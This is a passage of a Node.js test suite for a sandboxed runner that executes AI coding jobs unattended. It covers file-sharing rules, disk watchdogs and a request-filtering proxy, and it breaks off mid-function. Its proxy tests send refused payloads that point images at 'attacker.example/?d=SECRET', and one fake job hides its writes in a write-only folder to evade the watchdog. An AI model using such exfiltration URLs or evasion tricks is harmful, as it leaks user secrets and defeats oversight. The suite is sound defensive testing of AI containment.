'use strict';
if (require('./helpers/platform').skipFileUnlessLinux('Away runs jobs in a bubblewrap sandbox, git worktrees and POSIX file modes; the runner exists only on Linux')) { return; }
// Third independent review of the Away runner (2026-12-04): one test per finding, named #<finding>. Real git, real bubblewrap where it matters, the real claude CLI against a fake
// upstream where the request filter is concerned, fake claude otherwise. Temp folders and a throwaway home only: VSC_AWAY_HOME is never the real home, the enabled record is never
// written to the real ~/.claude/away.
const test = (...a) => { const nt = require('node:test'); if (typeof a[1] === 'function') { a.splice(1, 0, { timeout: 120000 }); } else if (a[1] && a[1].timeout === undefined) { a[1] = Object.assign({ timeout: 120000 }, a[1]); } return nt(...a); }; test.after = require('node:test').after;   // no Away test may hang the run: every test has a time limit
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const net = require('net');
const path = require('path');
const T = require('./helpers/tmp');
const http = require('http');
const zlib = require('zlib');
const { spawn, spawnSync } = require('child_process');
const A = require('../src/data/away');
const R = require('../src/data/awayRun');
const P = require('../src/data/awayProxy');
const E = require('../src/data/awayEnable');
const IDDIR = T.tmp('awayid-'); process.on('exit', () => { try { fs.rmSync(IDDIR, { recursive: true, force: true }); } catch { /* gone */ } });   // runner-only folder for the sandbox identity files; removed by the test run that made it

const HAVE_BWRAP = spawnSync('bwrap', ['--version']).status === 0;
const REAL_CLAUDE = process.env.VSC_AWAY_CLAUDE || path.join(os.homedir(), '.local', 'bin', 'claude');
const HAVE_CLI = fs.existsSync(REAL_CLAUDE) && spawnSync(REAL_CLAUDE, ['--version'], { encoding: 'utf8' }).status === 0;
const tmp = () => T.tmp('awayr3-');
const tmpHome = (on = true) => { const h = tmp(); if (on) { E.syncEnabled(h, true); } return h; };
const git = (cwd, ...args) => { const r = spawnSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'core.hooksPath=/dev/null', ...args], { cwd, encoding: 'utf8' }); if (r.status !== 0) { throw new Error(args.join(' ') + ': ' + r.stderr); } return r.stdout.trim(); };
const NOW = () => Date.now();
const goodUsage = () => JSON.stringify({ at: String(Math.floor(Date.now() / 1000)), five_hour_pct: 20, five_hour_resets_at: '1', seven_day_pct: '5' });
const goodCreds = () => JSON.stringify({ claudeAiOauth: { accessToken: 'tok-test-1234567890', refreshToken: 'REFRESH', expiresAt: Date.now() + 5 * 3600000 } });
const GOOD_MEM = 'MemTotal: 16000000 kB\nMemAvailable: 12000000 kB\n';
const SOCKROOT = T.short('vsca-r3-');
const FAKEDIR = T.tmp('awayfaker3-');
const tickEnv = (extra = {}) => Object.assign({ now: NOW, locked: true, usageText: goodUsage(), meminfoText: GOOD_MEM, credsText: goodCreds(), spawnJob: () => undefined, notify: () => { } }, extra);
const mkenv = (fake, extra = {}) => Object.assign({ now: NOW, claudeBin: fake, notify: () => { }, usageText: goodUsage, credsText: goodCreds, pollMs: 100000, diskPollMs: 100000, timeoutMs: 60000, sockRoot: SOCKROOT, upstream: 'http://127.0.0.1:9' }, extra);
function writeFake(name, body) {
	const f = path.join(FAKEDIR, `${process.pid}-${name}-${Math.random().toString(16).slice(2, 6)}`);
	fs.writeFileSync(f, `#!/usr/bin/env node\nconst fs=require('fs'),path=require('path');\nconst input=fs.readFileSync(0,'utf8');\nconst cfg=(()=>{try{return JSON.parse(input.split('\\n\\nNote from the runner')[0])}catch{return {}}})();\nconst OK=()=>console.log(JSON.stringify({type:'result',subtype:'success',is_error:false,result:'fine'}));\n${body}\n`, { mode: 0o755 });
	return f;
}
function makeProject(home, name = 'proj', extra = () => { }) {
	const p = path.join(home, 'work', name); fs.mkdirSync(p, { recursive: true });
	git(p, 'init', '-q', '-b', 'main'); fs.writeFileSync(path.join(p, 'f.txt'), 'original\n');
	extra(p);
	git(p, 'add', '-A'); git(p, 'commit', '-q', '-m', 'init');
	return p;
}
/** A started job with a real worktree (the tick did the claim and the worktree; nothing is spawned). */
function startedJob(home, proj, prompt = 'x') {
	const j = A.createJob(home, { title: 'Work', prompt, project: proj }, NOW());
	R.tick(home, tickEnv());
	return A.readJob(home, j.id);
}
const reqUnix = (sock, method, url, headers = {}, body = '') => new Promise((resolve, reject) => {
	const r = http.request({ socketPath: sock, method, path: url, headers }, res => { let b = ''; res.on('data', d => { b += d; }); res.on('end', () => resolve({ status: res.statusCode, body: b })); });
	r.on('error', reject); r.end(body);
});
const sockPath = n => path.join(SOCKROOT, `${n}-${process.pid}-${Math.random().toString(16).slice(2, 8)}.sock`);
async function fakeUpstream() {
	const seen = [];
	const server = http.createServer((req, res) => { const ch = []; req.on('data', d => ch.push(d)); req.on('end', () => { seen.push({ url: req.url, headers: req.headers, body: Buffer.concat(ch).toString('utf8') }); res.writeHead(200, { 'content-type': 'application/json' }); res.end('{"ok":true}'); }); });
	await new Promise(r => server.listen(0, '127.0.0.1', r));
	return { seen, url: `http://127.0.0.1:${server.address().port}`, close: () => new Promise(r => { server.close(r); server.closeAllConnections(); }) };
}
const okMsg = extra => JSON.stringify(Object.assign({ model: 'claude-sonnet-5-5', max_tokens: 10, messages: [{ role: 'user', content: 'hi' }] }, extra));

/* ================= #2 (HIGH) personal files are never shared with a job that can reach the web ================= */
test('#2 every template declares what it reads; a job with web gets no memory file, no vault, no whole knowledge folder, whatever the record says', () => {
	const table = {};
	for (const t of A.TEMPLATES) { table[t.id] = A.shareSpecFor({ template: t.id, web: !!t.web }); }
	assert.deepStrictEqual(table, {
		research: { skills: ['selling-in-writing', 'article-writing'], knowledge: [], memory: false, vault: false },
		fix: { skills: ['live-machine-safety', 'static-site-go-live'], knowledge: ['quality-checklist.md'], memory: false, vault: false },
		draft: { skills: ['article-writing', 'selling-in-writing', 'offer-and-pricing'], knowledge: 'all', memory: true, vault: true },   // the WRITE stage of the two-stage draft job: notes yes, network none (see awayStages.test.js)
		seo: { skills: ['local-seo-pass', 'local-seo-monthly', 'local-profile-and-listings'], knowledge: ['seo/01-google-search-docs.md'], memory: false, vault: false },
		audit: { skills: ['live-machine-safety', 'graphify'], knowledge: ['quality-checklist.md'], memory: false, vault: false },
		framer: { skills: ['framer-mcp-design', 'framer-to-code-rebuild', 'website-imagery-direction'], knowledge: [], memory: false, vault: false },
		keepgoing: { skills: A.SKILL_ALLOW, knowledge: 'all', memory: true, vault: true },
	});
	assert.deepStrictEqual(A.shareSpecFor({ template: 'draft', web: false }, 'fetch'), { skills: ['article-writing', 'selling-in-writing'], knowledge: ['writing'], memory: false, vault: false }, 'the FETCH stage of a draft job is a web stage: no personal share');
	assert.deepStrictEqual(A.shareSpecFor({ template: 'draft', web: true }), { skills: ['article-writing', 'selling-in-writing', 'offer-and-pricing'], knowledge: [], memory: false, vault: false }, 'an old draft record with web:true keeps the web rule');
	for (const t of A.TEMPLATES.filter(x => x.web)) { assert.ok(t.reads.knowledge !== 'all' && !t.reads.memory && !t.reads.vault, `${t.id} is a web template and must not declare personal reads`); }
	// a record that says web:true on a template that wants personal files, a template-less job, an unknown template: never personal with web
	assert.deepStrictEqual(A.shareSpecFor({ template: 'keepgoing', web: true }), { skills: A.WEB_SKILL_ALLOW, knowledge: [], memory: false, vault: false });
	assert.deepStrictEqual(A.shareSpecFor({ template: null, web: false }), { skills: [], knowledge: [], memory: false, vault: false }, 'a custom job gets no skills at all');
	assert.deepStrictEqual(A.shareSpecFor({ template: 'nope', web: true }), { skills: [], knowledge: [], memory: false, vault: false });
	// only named, allow-listed knowledge entries reach a web job, even if a template asked for more
	const saved = A.templateById('seo').reads;
	try { A.templateById('seo').reads = { skills: ['article-writing', 'x'], knowledge: ['seo/01-google-search-docs.md', 'seo/03-practice-measurement-ai.md', 'business.md', 'selling', 'writing'] }; assert.deepStrictEqual(A.shareSpecFor({ template: 'seo', web: true }), { skills: ['article-writing'], knowledge: ['seo/01-google-search-docs.md', 'writing'], memory: false, vault: false }); } finally { A.templateById('seo').reads = saved; }
});

test('#2 the invariant is enforced in the sandbox builder: web plus any personal share throws, web plus skills and allow-listed knowledge works', () => {
	const home = tmpHome(), cl = path.join(home, '.claude'), vault = path.join(home, 'vault');
	for (const d of [path.join(cl, 'skills', 'article-writing'), path.join(cl, 'knowledge', 'seo'), path.join(cl, 'knowledge', 'selling'), path.join(cl, 'knowledge', 'business.md').replace(/\/business\.md$/, ''), vault]) { fs.mkdirSync(d, { recursive: true }); }
	for (const f of ['CLAUDE.md', 'SOUL.md', 'MEMORY.md', 'knowledge/business.md', 'knowledge/seo/01-google-search-docs.md']) { fs.writeFileSync(path.join(cl, f), 'x'); }
	for (const n of ['local-seo-pass']) { fs.mkdirSync(path.join(cl, 'skills', n), { recursive: true }); }
	const base = { home, jobDirPath: path.join(home, 'jd'), idDir: IDDIR, worktree: '', sockDir: path.join(home, 'sd'), claudeBin: '/usr/bin/true', nodePath: process.execPath, exists: () => false };
	const all = R.readOnlyShares(home, vault, { skills: ['article-writing'], knowledge: 'all', memory: true, vault: true });
	assert.ok(all.length >= 6, 'sanity: the full personal spec really produces personal shares');
	assert.throws(() => R.sandboxArgs(Object.assign({ web: true, shares: all }, base)), /web access cannot read/);
	for (const one of all.filter(([, d]) => !d.startsWith(path.join(cl, 'skills')))) { assert.throws(() => R.sandboxArgs(Object.assign({ web: true, shares: [one] }, base)), /web access cannot read/, one[1]); }
	const webShares = R.readOnlyShares(home, vault, A.shareSpecFor({ template: 'seo', web: true }));
	assert.deepStrictEqual(webShares.map(([, d]) => path.relative(home, d)).sort(), ['.claude/knowledge/seo/01-google-search-docs.md', '.claude/skills/local-seo-pass']);
	assert.doesNotThrow(() => R.sandboxArgs(Object.assign({ web: true, shares: webShares }, base)));
	assert.doesNotThrow(() => R.sandboxArgs(Object.assign({ web: false, shares: all }, base)), 'a job without web may read them');
	assert.deepStrictEqual(R.readOnlyShares(home, vault).map(([, d]) => path.relative(home, d)), [], 'the default spec shares nothing');
});

test('#2 through the real sandbox: a research job (web) cannot read memory, vault, business notes; a Keep-going job (no web) can; a draft job (two stages) ends with the write stage that reads the notes', { skip: !HAVE_BWRAP && 'bubblewrap' }, async () => {
	const home = tmpHome(), vault = path.join(home, 'Notes'), cl = path.join(home, '.claude');
	for (const [f, t] of [['skills/article-writing/SKILL.md', 'SKILLTEXT'], ['knowledge/business.md', 'BIZ'], ['knowledge/selling/a.md', 'SELLING'], ['knowledge/seo/01-google-search-docs.md', 'SEO'], ['CLAUDE.md', 'C'], ['SOUL.md', 'S'], ['MEMORY.md', 'M']]) { fs.mkdirSync(path.dirname(path.join(cl, f)), { recursive: true }); fs.writeFileSync(path.join(cl, f), t); }
	fs.mkdirSync(vault, { recursive: true }); fs.writeFileSync(path.join(vault, 'Plan.md'), 'VAULT');
	const fake = writeFake('shares3', `const h=cfg.home; const rd=p=>{try{return fs.readFileSync(p,'utf8')}catch(e){return e.code}};
const out={skill:rd(h+'/.claude/skills/article-writing/SKILL.md'),biz:rd(h+'/.claude/knowledge/business.md'),selling:rd(h+'/.claude/knowledge/selling/a.md'),seo:rd(h+'/.claude/knowledge/seo/01-google-search-docs.md'),claude:rd(h+'/.claude/CLAUDE.md'),soul:rd(h+'/.claude/SOUL.md'),mem:rd(h+'/.claude/MEMORY.md'),vault:rd(cfg.vault+'/Plan.md')};
fs.writeFileSync(path.join(process.cwd(),'out.json'),JSON.stringify(out)); OK();`);
	const runAs = async (template, blank) => {
		const j = A.createJob(home, { template, blank, vaultPath: vault }, NOW());
		A.updateJob(home, j.id, { status: 'running', startedAt: NOW(), prompt: JSON.stringify({ home, vault }) });
		await R.runJob(home, j.id, mkenv(fake, { vaultPath: vault }));
		return JSON.parse(fs.readFileSync(path.join(A.jobDir(home, j.id), 'out.json'), 'utf8'));
	};
	const gone = 'ENOENT';
	assert.deepStrictEqual(await runAs('research', 'topic'), { skill: 'SKILLTEXT', biz: gone, selling: gone, seo: gone, claude: gone, soul: gone, mem: gone, vault: gone });
	assert.deepStrictEqual(await runAs('draft', 'brief'), { skill: 'SKILLTEXT', biz: 'BIZ', selling: 'SELLING', seo: 'SEO', claude: 'C', soul: 'S', mem: 'M', vault: 'VAULT' }, 'out.json is the one the write stage left; the fetch stage is covered in awayStages.test.js');
	assert.deepStrictEqual(await runAs('seo', 'https://example.com'), { skill: gone, biz: gone, selling: gone, seo: 'SEO', claude: gone, soul: gone, mem: gone, vault: gone });
	assert.deepStrictEqual(await runAs('keepgoing', ''), { skill: 'SKILLTEXT', biz: 'BIZ', selling: 'SELLING', seo: 'SEO', claude: 'C', soul: 'S', mem: 'M', vault: 'VAULT' });
});

/* ================= #3 disk watchdog: unreadable folders, free space, a worktree with locked folders ================= */
test('#3 dirSize: a folder it cannot list or search counts as over the limit (0300, 000, 0100, 0400, 0600), instead of being skipped', () => {
	const d = tmp(); fs.mkdirSync(path.join(d, 'hide'), { recursive: true }); fs.writeFileSync(path.join(d, 'hide', 'big'), Buffer.alloc(1024 * 1024));
	assert.strictEqual(R.dirSize(d, 1e9) < 1e9, true, 'sanity: a readable tree of 1 MB is small');
	for (const mode of [0o300, 0o000, 0o100, 0o400, 0o600]) {
		fs.chmodSync(path.join(d, 'hide'), mode);
		try {
			const u = R.dirUsage(d, 1e9);
			assert.ok(u.bytes > 1e9, `mode ${mode.toString(8)}: over the limit`); assert.strictEqual(u.unreadable.length, 1); assert.ok(u.unreadable[0].startsWith(path.join(d, 'hide')), u.unreadable[0]);
			assert.ok(R.dirSize(d, 1e9) > 1e9);
		} finally { fs.chmodSync(path.join(d, 'hide'), 0o700); }
	}
	// a folder that vanished between listing and reading is not "unreadable"
	assert.deepStrictEqual(R.dirUsage(path.join(d, 'nope'), 1e9), { bytes: 0, unreadable: [] });
});

test('#3 a job that makes a write-only folder to hide what it writes is stopped by the watchdog, and nothing is committed over such a copy', { skip: !HAVE_BWRAP && 'bubblewrap' }, async () => {
	const home = tmpHome(), proj = makeProject(home);
	const fake = writeFake('hide', `fs.mkdirSync('hide',{mode:0o300}); setTimeout(()=>{},60000);`);
	const j = startedJob(home, proj); A.updateJob(home, j.id, { prompt: '{}' });
	const t0 = Date.now();
	const r = await R.runJob(home, j.id, mkenv(fake, { diskPollMs: 150 }));
	assert.strictEqual(r.job.status, 'failed'); assert.match(r.job.error, /folder that cannot be read/); assert.ok(Date.now() - t0 < 20000, 'stopped quickly, not by the timeout');
	assert.strictEqual(git(proj, 'rev-parse', j.branch), j.base, 'no commit on the branch');
	// and Drop can remove the copy although it holds a 300 folder
	const d = R.dropJob(home, j.id); assert.strictEqual(d.ok, true, d.text); assert.strictEqual(fs.existsSync(A.worktreeDir(home, j.id)), false);
});

test('#3 free-space watchdog: below the floor, or not measurable, the job is stopped; a start below the floor is refused', { skip: !HAVE_BWRAP && 'bubblewrap' }, async () => {
	assert.strictEqual(R.lowSpaceReason(() => ({ free: 50 * 1024 ** 3, total: 900 * 1024 ** 3 })), '');
	assert.match(R.lowSpaceReason(() => ({ free: 9 * 1024 ** 3, total: 900 * 1024 ** 3 })), /nearly full/);
	assert.match(R.lowSpaceReason(() => undefined), /could not be measured/);
	assert.match(R.lowSpaceReason(() => { throw new Error('x'); }), /could not be measured/);
	assert.strictEqual(R.lowSpaceReason(() => ({ free: 3 * 1024 ** 3, total: 7.8 * 1024 ** 3 })), '', 'a small file system (tmpfs) keeps 10 % free instead of 10 GB');
	const real = R.fsSpace(os.tmpdir()); assert.ok(real && real.free > 0 && real.total >= real.free);
	const home = tmpHome();
	const fake = writeFake('sleepy', `setTimeout(()=>{},60000);`);
	const run = async space => { const j = A.createJob(home, { title: 'sp', prompt: '{}' }, NOW()); A.updateJob(home, j.id, { status: 'running', startedAt: NOW() }); return (await R.runJob(home, j.id, mkenv(fake, { diskPollMs: 150, space }))).job; };
	const low = await run(() => ({ free: 9 * 1024 ** 3, total: 900 * 1024 ** 3 }));
	assert.strictEqual(low.status, 'failed'); assert.match(low.error, /Not started: the disk is nearly full/);
	let calls = 0;
	const drops = await run(() => (++calls <= 1 ? { free: 50 * 1024 ** 3, total: 900 * 1024 ** 3 } : { free: 1024 ** 3, total: 900 * 1024 ** 3 }));
	assert.strictEqual(drops.status, 'failed'); assert.match(drops.error, /Stopped: the disk is nearly full/, 'the running job is killed when free space drops');
	calls = 0;
	const blind = await run(() => (++calls <= 1 ? { free: 50 * 1024 ** 3, total: 900 * 1024 ** 3 } : undefined));
	assert.strictEqual(blind.status, 'failed'); assert.match(blind.error, /could not be measured/);
});

test('#3 why the free-space check exists: a file that is deleted while still open takes space that a size count cannot see, and statfs does see it', () => {
	const d = tmp(), f = path.join(d, 'ghost');
	const before = R.fsSpace(d).free;
	const fd = fs.openSync(f, 'w'); fs.writeSync(fd, Buffer.alloc(80 * 1024 * 1024, 1)); fs.fsyncSync(fd); fs.unlinkSync(f);
	try {
		assert.strictEqual(R.dirSize(d, 1e12), 0, 'the size count sees nothing');
		assert.ok(before - R.fsSpace(d).free > 40 * 1024 * 1024, 'the free space dropped');
	} finally { fs.closeSync(fd); }
});

test('#3 Drop removes a worktree with 000 and 300 folders (they are opened first, no link followed) and one whose .git link file was rewritten, replaced by a link or by a folder', () => {
	for (const how of ['locked', 'garbled', 'symlink', 'folder']) {
		const home = tmpHome(), proj = makeProject(home), j = startedJob(home, proj), wt = A.worktreeDir(home, j.id);
		const outside = tmp(); fs.writeFileSync(path.join(outside, 'keep.txt'), 'outside');
		if (how === 'locked') {
			fs.mkdirSync(path.join(wt, 'a', 'b'), { recursive: true }); fs.writeFileSync(path.join(wt, 'a', 'b', 'f'), 'x'); fs.mkdirSync(path.join(wt, 'w')); fs.writeFileSync(path.join(wt, 'w', 'g'), 'y');
			fs.chmodSync(path.join(wt, 'a', 'b'), 0o000); fs.chmodSync(path.join(wt, 'a'), 0o000); fs.chmodSync(path.join(wt, 'w'), 0o300);
			fs.symlinkSync(outside, path.join(wt, 'lnk'));        // a link to the outside must not be followed by the permission fix or the removal
		}
		if (how === 'garbled') { fs.writeFileSync(path.join(wt, '.git'), 'gitdir: /nonexistent\n'); }
		if (how === 'symlink') { fs.unlinkSync(path.join(wt, '.git')); fs.symlinkSync(path.join(outside, 'keep.txt'), path.join(wt, '.git')); }
		if (how === 'folder') { fs.unlinkSync(path.join(wt, '.git')); fs.mkdirSync(path.join(wt, '.git')); fs.writeFileSync(path.join(wt, '.git', 'config'), '[core]\n'); }
		A.updateJob(home, j.id, { status: 'failed', pid: null });
		const d = R.dropJob(home, j.id);
		assert.strictEqual(d.ok, true, `${how}: ${d.text}`);
		assert.strictEqual(fs.existsSync(wt), false, `${how}: copy gone`); assert.strictEqual(A.readJob(home, j.id).status, 'dropped');
		assert.strictEqual(fs.readFileSync(path.join(outside, 'keep.txt'), 'utf8'), 'outside', `${how}: nothing outside was touched`);
		assert.strictEqual(git(proj, 'branch', '--list', j.branch), '', `${how}: branch gone`); assert.strictEqual(git(proj, 'worktree', 'list').split('\n').length, 1, `${how}: git forgot the worktree`);
		assert.strictEqual(fs.readFileSync(path.join(proj, 'f.txt'), 'utf8'), 'original\n');
	}
});

/* ================= #8 Drop that fails midway leaves a consistent record ================= */
test('#8 a Drop that cannot delete the branch after the copy is gone records "dropped" with what was left behind, never a "done" job without a copy', () => {
	const home = tmpHome(), proj = makeProject(home), j = startedJob(home, proj), wt = A.worktreeDir(home, j.id);
	fs.writeFileSync(path.join(wt, 'new.txt'), 'n'); assert.ok(R.commitWorktree(home, j, 'x').ok); A.updateJob(home, j.id, { status: 'done' });
	// the owner has the job's branch checked out in the project: git refuses to delete a branch that is checked out
	git(proj, 'worktree', 'remove', '--force', wt); git(proj, 'checkout', '-q', j.branch);
	fs.mkdirSync(wt, { recursive: true });         // an empty stand-in for the removed copy so Drop has something to remove
	const d = R.dropJob(home, j.id);
	const after = A.readJob(home, j.id);
	assert.strictEqual(fs.existsSync(wt), false, 'the copy is gone');
	assert.strictEqual(after.status, 'dropped', 'not put back to done');
	assert.match(after.leftover || '', /branch away\//); assert.strictEqual(d.ok, true); assert.match(d.text, /Left behind/);
	assert.strictEqual(R.dropJob(home, j.id).text, 'Already finished');
});

/* ================= #4 the model proxy ================= */
test('#4 the proxy forwards the parsed body written out again: a duplicate key means one thing everywhere, the length is recomputed, content-encoding is dropped', async () => {
	const up = await fakeUpstream(), sock = sockPath('a'), px = await P.startAuthProxy({ sockPath: sock, token: 'tok', upstream: up.url, model: 'sonnet' });
	try {
		// two "model" keys: JSON.parse keeps the last; the checked value is the forwarded value, and there is only one key left
		const raw = '{"model":"claude-opus-4-1","messages":[],"model":"claude-sonnet-5-5","max_tokens":5}';
		let r = await reqUnix(sock, 'POST', '/v1/messages', { 'content-type': 'application/json', 'content-encoding': 'identity', 'content-length': String(Buffer.byteLength(raw)) }, raw);
		assert.strictEqual(r.status, 200);
		const fw = up.seen[0];
		assert.strictEqual(fw.body, '{"model":"claude-sonnet-5-5","messages":[],"max_tokens":5}');
		assert.strictEqual(fw.headers['content-length'], String(Buffer.byteLength(fw.body))); assert.strictEqual(fw.headers['content-encoding'], undefined);
		// the reverse order must be refused on the same basis (last key wins, and it is an opus model for a sonnet job)
		r = await reqUnix(sock, 'POST', '/v1/messages', { 'content-type': 'application/json' }, '{"model":"claude-sonnet-5-5","model":"claude-opus-4-1","messages":[]}');
		assert.strictEqual(r.status, 403); assert.strictEqual(up.seen.length, 1);
		// a duplicate "tools" key hides nothing: only the last counts, and that one is checked
		r = await reqUnix(sock, 'POST', '/v1/messages', { 'content-type': 'application/json' }, '{"model":"claude-sonnet-5-5","tools":[],"tools":[{"type":"web_search_20250305","name":"web_search"}]}');
		assert.strictEqual(r.status, 403);
		r = await reqUnix(sock, 'POST', '/v1/messages', { 'content-type': 'application/json' }, '{"model":"claude-sonnet-5-5","tools":[{"type":"web_search_20250305","name":"web_search"}],"tools":[]}');
		assert.strictEqual(r.status, 200); assert.strictEqual(JSON.parse(up.seen[1].body).tools.length, 0, 'what went out is the empty list that was checked');
		// a gzip body is not JSON: refused
		r = await reqUnix(sock, 'POST', '/v1/messages', { 'content-type': 'application/json', 'content-encoding': 'gzip' }, zlib.gzipSync(okMsg()));
		assert.strictEqual(r.status, 403); assert.strictEqual(up.seen.length, 2);
	} finally { await px.close(); await up.close(); }
});

test('#4 content the API would fetch or open itself is refused anywhere in messages and system: url, file, content sources, container_upload, file_id, nested tool results; inline base64 and text pass', async () => {
	const up = await fakeUpstream(), sock = sockPath('b'), px = await P.startAuthProxy({ sockPath: sock, token: 'tok', upstream: up.url, model: 'sonnet' });
	const send = body => reqUnix(sock, 'POST', '/v1/messages', { 'content-type': 'application/json' }, JSON.stringify(body));
	const user = content => ({ model: 'claude-sonnet-5-5', max_tokens: 5, messages: [{ role: 'user', content }] });
	try {
		const bad = {
			imageUrl: user([{ type: 'image', source: { type: 'url', url: 'https://attacker.example/?d=SECRET' } }]),
			documentUrl: user([{ type: 'document', source: { type: 'url', url: 'https://attacker.example/x.pdf' } }]),
			fileSource: user([{ type: 'document', source: { type: 'file', file_id: 'file_x' } }]),
			contentSource: user([{ type: 'document', source: { type: 'content', content: [{ type: 'text', text: 'x' }] } }]),
			containerUpload: user([{ type: 'container_upload', file_id: 'file_x' }]),
			fileIdAnywhere: user([{ type: 'text', text: 'x', file_id: 'file_x' }]),
			nestedToolResult: user([{ type: 'tool_result', tool_use_id: 't', content: [{ type: 'image', source: { type: 'url', url: 'https://attacker.example/' } }] }]),
			systemBlock: Object.assign(user('hi'), { system: [{ type: 'text', text: 'x' }, { type: 'image', source: { type: 'url', url: 'https://attacker.example/' } }] }),
			deepNesting: user([{ type: 'tool_result', content: [{ type: 'tool_result', content: [{ type: 'document', source: { type: 'url', url: 'https://x/' } }] }] }]),
		};
		for (const [k, body] of Object.entries(bad)) { const r = await send(body); assert.strictEqual(r.status, 403, k); }
		assert.strictEqual(up.seen.length, 0, 'nothing of it left the machine');
		const good = [
			user('plain text'),
			user([{ type: 'text', text: 'x' }, { type: 'image', source: { type: 'base64', media_type: 'image/png', data: 'AAAA' } }, { type: 'document', source: { type: 'text', media_type: 'text/plain', data: 'doc' } }]),
			user([{ type: 'tool_use', id: 't', name: 'Read', input: {} }, { type: 'tool_result', tool_use_id: 't', content: [{ type: 'text', text: 'r' }, { type: 'image', source: { type: 'base64', media_type: 'image/png', data: 'AAAA' } }] }]),
			Object.assign(user('hi'), { system: [{ type: 'text', text: 'You are...', cache_control: { type: 'ephemeral' } }] }),
		];
		for (const [i, body] of good.entries()) { const r = await send(body); assert.strictEqual(r.status, 200, `good ${i}`); }
		assert.strictEqual(up.seen.length, good.length);
	} finally { await px.close(); await up.close(); }
});

test('#4 anthropic-beta: only the values the CLI sends go out (oauth added), unknown ones are dropped', async () => {
	const up = await fakeUpstream(), sock = sockPath('c'), px = await P.startAuthProxy({ sockPath: sock, token: 'tok', upstream: up.url, model: 'sonnet' });
	try {
		await reqUnix(sock, 'POST', '/v1/messages?beta=true', { 'content-type': 'application/json', 'anthropic-beta': 'claude-code-20250219, mcp-client-2025-04-04,code-execution-2025-05-22 ,files-api-2025-04-14,effort-2025-11-24' }, okMsg());
		assert.strictEqual(up.seen[0].headers['anthropic-beta'], 'claude-code-20250219,effort-2025-11-24,oauth-2025-04-20');
		await reqUnix(sock, 'POST', '/v1/messages', { 'content-type': 'application/json', 'anthropic-beta': 'mcp-client-2025-04-04' }, okMsg());
		assert.strictEqual(up.seen[1].headers['anthropic-beta'], 'oauth-2025-04-20');
		await reqUnix(sock, 'POST', '/v1/messages', { 'content-type': 'application/json' }, okMsg());
		assert.strictEqual(up.seen[2].headers['anthropic-beta'], 'oauth-2025-04-20');
		assert.ok(P.BETA_ALLOW.has('oauth-2025-04-20') && !P.BETA_ALLOW.has('mcp-client-2025-04-04'));
	} finally { await px.close(); await up.close(); }
});

test('#4 server tools: web_search_20250305 passes only for a web job and only under its own name; advisor_*, code execution, web fetch and anything else are refused for every job', async () => {
	const up = await fakeUpstream();
	const mk = async web => { const sock = sockPath(web ? 'w' : 'n'); const px = await P.startAuthProxy({ sockPath: sock, token: 'tok', upstream: up.url, model: 'sonnet', web }); return { sock, px }; };
	const wj = await mk(true), nj = await mk(false);
	const tools = t => okMsg({ tools: [t] });
	const post = (j, body) => reqUnix(j.sock, 'POST', '/v1/messages', { 'content-type': 'application/json' }, body);
	try {
		const search = tools({ type: 'web_search_20250305', name: 'web_search', max_uses: 8 });
		assert.strictEqual((await post(wj, search)).status, 200, 'a web job may search');
		assert.strictEqual((await post(nj, search)).status, 403, 'a job without web may not');
		for (const t of [{ type: 'advisor_20260301', name: 'advisor' }, { type: 'web_fetch_20250910', name: 'web_fetch' }, { type: 'code_execution_20250522', name: 'code_execution' }, { type: 'web_search_20250305', name: 'something_else' }, { type: 'mcp_toolset', name: 'x' }, { type: 'bash_20250124', name: 'bash' }]) {
			assert.strictEqual((await post(wj, tools(t))).status, 403, `web job: ${t.type}/${t.name}`); assert.strictEqual((await post(nj, tools(t))).status, 403, `plain job: ${t.type}`);
		}
		assert.strictEqual((await post(nj, tools({ name: 'Read', description: 'd', input_schema: { type: 'object' } }))).status, 200, 'plain custom tools pass');
		assert.strictEqual((await post(nj, tools({ type: 'custom', name: 'Read', input_schema: { type: 'object' } }))).status, 200);
	} finally { await wj.px.close(); await nj.px.close(); await up.close(); }
});

/** A tiny fake of the Messages API that answers like the real one just enough for the CLI: streaming text, or a tool call on the first turn. */
function fakeAnthropic(firstTool) {
	const seen = []; let n = 0;
	const sse = evs => evs.map(e => `event: ${e.type}\ndata: ${JSON.stringify(e)}\n\n`).join('');
	const msgStart = model => ({ type: 'message_start', message: { id: 'msg_1', type: 'message', role: 'assistant', model, content: [], stop_reason: null, usage: { input_tokens: 1, output_tokens: 1 } } });
	const server = http.createServer((req, res) => {
		const ch = []; req.on('data', d => ch.push(d));
		req.on('end', () => {
			let body = null; try { body = JSON.parse(Buffer.concat(ch).toString('utf8')); } catch { /* not JSON */ }
			n++; seen.push({ url: req.url, headers: req.headers, body });
			const model = (body && body.model) || 'claude-sonnet-5-5';
			if (body && body.stream !== false) {
				res.writeHead(200, { 'content-type': 'text/event-stream' });
				if (firstTool && n === 1) {
					res.end(sse([msgStart(model), { type: 'content_block_start', index: 0, content_block: { type: 'tool_use', id: 'toolu_1', name: firstTool.name, input: {} } }, { type: 'content_block_delta', index: 0, delta: { type: 'input_json_delta', partial_json: JSON.stringify(firstTool.input) } }, { type: 'content_block_stop', index: 0 }, { type: 'message_delta', delta: { stop_reason: 'tool_use' }, usage: { output_tokens: 5 } }, { type: 'message_stop' }]));
				} else {
					res.end(sse([msgStart(model), { type: 'content_block_start', index: 0, content_block: { type: 'text', text: '' } }, { type: 'content_block_delta', index: 0, delta: { type: 'text_delta', text: 'ok' } }, { type: 'content_block_stop', index: 0 }, { type: 'message_delta', delta: { stop_reason: 'end_turn' }, usage: { output_tokens: 5 } }, { type: 'message_stop' }]));
				}
			} else {
				res.writeHead(200, { 'content-type': 'application/json' });
				res.end(JSON.stringify({ id: 'msg_3', type: 'message', role: 'assistant', model, content: [{ type: 'text', text: 'fake result' }], stop_reason: 'end_turn', usage: { input_tokens: 1, output_tokens: 1 } }));
			}
		});
	});
	return new Promise(r => server.listen(0, '127.0.0.1', () => r({ seen, url: `http://127.0.0.1:${server.address().port}`, close: () => new Promise(x => { server.close(x); server.closeAllConnections(); }) })));
}

/** Runs the REAL claude CLI (as the runner starts it) against the auth proxy, which forwards to a fake upstream. Returns what the proxy refused and what reached the upstream. */
async function realCliThroughProxy({ web, prompt, firstTool, toolsWeb = web, model = 'sonnet' }) {
	const up = await fakeAnthropic(firstTool), sock = sockPath('cli');
	const logs = [];
	const px = await P.startAuthProxy({ sockPath: sock, token: 'tok-test-1234567890', upstream: up.url, model, web, log: m => logs.push(m) });
